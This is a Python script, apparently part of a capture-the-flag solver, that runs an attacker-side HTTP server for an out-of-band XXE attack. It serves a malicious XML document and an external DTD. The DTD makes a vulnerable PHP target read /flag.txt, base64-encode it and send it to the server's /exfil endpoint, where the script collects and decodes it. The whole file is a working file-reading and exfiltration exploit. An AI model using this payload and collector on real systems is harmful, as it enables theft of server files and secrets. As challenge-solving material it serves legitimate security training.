#!/usr/bin/env python3
# OOB-XXE collaborator used by the CI solver. Serves the two-stage XXE payload
# and logs the exfiltrated (base64) flag that the target fetches back.
import base64
import re
import sys
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HOST = sys.argv[1] if len(sys.argv) > 1 else "attacker"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 8000
SELF = f"http://{HOST}:{PORT}"

# Stage 1: fetched by the target as the "XML to validate". It pulls the DTD from
# us, which defines an entity that reads /flag.txt (base64) and exfils it back.
STAGE1 = f"""<?xml version="1.0" ?>
<!DOCTYPE r [
<!ELEMENT r ANY >
<!ENTITY % sp SYSTEM "{SELF}/xxe.dtd">
%sp;
%param1;
]>
<r>&exfil;</r>
""".encode()

DTD = f"""<!ENTITY % data SYSTEM "php://filter/convert.base64-encode/resource=/flag.txt">
<!ENTITY % param1 "<!ENTITY exfil SYSTEM '{SELF}/exfil?d=%data;'>">
""".encode()

captured = []


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        path = self.path.split("?", 1)[0]
        if path == "/stage1.xml":
            body = STAGE1
        elif path == "/xxe.dtd":
            body = DTD
        elif path == "/exfil":
            q = urllib.parse.urlparse(self.path).query
            d = urllib.parse.parse_qs(q).get("d", [""])[0]
            captured.append(d)
            body = b"ok"
        elif path == "/collect":
            out = b""
            for d in captured:
                try:
                    out += base64.b64decode(d + "===") + b"\n"
                except Exception:
                    pass
            body = out or b"(nothing yet)"
        else:
            body = b"attacker"
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


ThreadingHTTPServer(("0.0.0.0", PORT), H).serve_forever()
